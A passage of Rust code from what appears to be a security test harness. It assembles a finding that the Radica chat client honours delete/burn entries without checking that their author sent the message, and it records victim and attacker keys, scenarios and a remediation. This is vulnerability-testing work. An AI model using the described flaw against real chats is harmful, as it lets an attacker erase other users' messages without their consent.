        remediation: "Check the entry author against the message sender/local user (and room participation) before honouring chat_delete/chat_burn; ignore delete/burn entries for messages the author did not send; consider binding deletion entries to the original message sender/room membership and requiring explicit user confirmation for remote deletions.".to_string(),
        target: format!("Radica client inbox handler (ui/src/freenet.ts:{}–{} @ {RADICA_CLIENT_COMMIT}, vendored snapshot)", source["handler_start_line"], source["handler_end_line"]),
        facts: facts.clone(),
        evidence,
        details: json!({
            "testnet_id": env.testnet_id,
            "client_handler_only": true,
            "room": room,
            "victim": victim_pk,
            "attacker": attacker_pk,
            "source": source,
            "handler_references_author": handler_references_author,
            "scenarios": out["scenarios"],
            "oracle_verdict": verdict,
            "radica_client_commit": RADICA_CLIENT_COMMIT,
            "limitation": "handler-level execution against a localStorage stub; the full browser UI runtime (IndexedDB/logStore) is not booted",
        }),
    };
    Ok(AttackRun { result, instance_id: None })
}
